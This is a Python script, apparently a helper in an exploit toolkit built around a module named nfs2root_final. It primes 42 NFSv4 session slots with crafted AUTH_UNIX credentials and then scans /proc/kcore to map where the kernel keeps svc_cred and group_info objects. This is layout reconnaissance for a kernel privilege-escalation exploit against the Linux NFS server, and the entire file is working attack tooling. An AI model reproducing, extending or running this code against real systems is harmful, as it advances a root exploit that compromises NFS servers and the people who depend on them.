#!/usr/bin/env python3
"""scan_layout.py -- ground truth for the slot svc_cred / group_info layout.

Primes 42 slots, each with a DISTINCT AUTH_UNIX cred (uid 0x11223300+i,
14 gids 0x22334400+14i+k), then reads the live kernel memory through
/proc/kcore: finds each slot cred by its unique uid and prints the real
cr_group_info pointer plus the head of the object it points to.

usage: sudo python3 scan_layout.py [host] [port]
"""
import os
import struct
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import nfs2root_final as F                        # noqa: E402
from kcore import KCore                           # noqa: E402

UID_BASE = int(os.environ.get("NG_UID", "0x11223300"), 0)
NG = int(os.environ.get("NG_N", "14"))


def gids_for(i):
    return [0x22334400 + NG * i + k for k in range(NG)]


def main():
    host = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
    nf = F.NFS(host, port)
    owner = b"lay-" + os.urandom(6).hex().encode()
    r = nf.call(F.compound(b"", [F.p32(F.OP_EXCHANGE_ID)
                                 + F.p64(int.from_bytes(os.urandom(8), "big"))
                                 + F.opaque(owner) + F.p32(0) + F.p32(0) + F.p32(0)]))
    st, ops = F.walk(r)
    clid = struct.unpack_from(">Q", r, ops[0][2])[0]
    nf.call(F.compound(b"", [F.create_session(clid, 1, F.CACHED, 4)]))
    r = nf.call(F.compound(b"", [F.create_session(clid, 2, F.CACHED, 42)]))
    st, ops = F.walk(r)
    sid = r[ops[0][2]:ops[0][2] + 16]
    for i in range(42):
        F.CRED[0] = (UID_BASE + i, gids_for(i), ("l%02d" % i).encode())
        nf.call(F.compound(b"", [F.sequence(sid, 1, 1, i)]), F.AUTH_UNIX)
    F.CRED[0] = None
    print("[*] primed session %s (uid base %#x, ngids=%d)"
          % (sid.hex(), UID_BASE, NG))

    kc = KCore()
    segs = [s for s in kc.segs if s[0] < 0xffffa00000000000]
    chunk = 1 << 25
    creds = []
    for lo, hi, off in segs:
        addr = lo
        while addr < hi:
            n = min(chunk, hi - addr)
            kc.f.seek(off + (addr - lo))
            try:
                data = kc.f.read(n)
            except OSError:
                addr += n
                continue
            for i in range(42):
                marker = struct.pack("<I", UID_BASE + i)
                j = data.find(marker)
                while j >= 0 and len(creds) < 42:
                    if j + 24 <= len(data) and \
                       struct.unpack_from("<I", data, j + 4)[0] == 0 and \
                       struct.unpack_from("<I", data, j + 16)[0] == F.AUTH_UNIX:
                        creds.append((UID_BASE + i, addr + j))
                        break
                    j = data.find(marker, j + 1)
            addr += n
    print("[*] slot creds found in memory: %d" % len(creds))
    objs = {}
    for uid, va in sorted(creds):
        gi = struct.unpack_from("<Q", kc.read(va + 8, 8), 0)[0]
        try:
            head = kc.read(gi, 8)
            usage, ngroups = struct.unpack_from("<iI", head, 0)
        except ValueError:
            usage = ngroups = -1
        print("  uid=%#010x cred@%#x slot@%#x cr_group_info=%#x "
              "align64=%s usage=%d ngroups=%d"
              % (uid, va, va - 8, gi, "yes" if gi % 64 == 0 else "no",
                 usage, ngroups))
        objs[gi] = (usage, ngroups)
    print("[*] distinct group_info pointers: %d" % len(objs))
    for gi, (usage, ngroups) in sorted(objs.items()):
        print("    %#x align64=%s usage=%d ngroups=%d"
              % (gi, "yes" if gi % 64 == 0 else "no", usage, ngroups))
    return 0


if __name__ == "__main__":
    sys.exit(main())
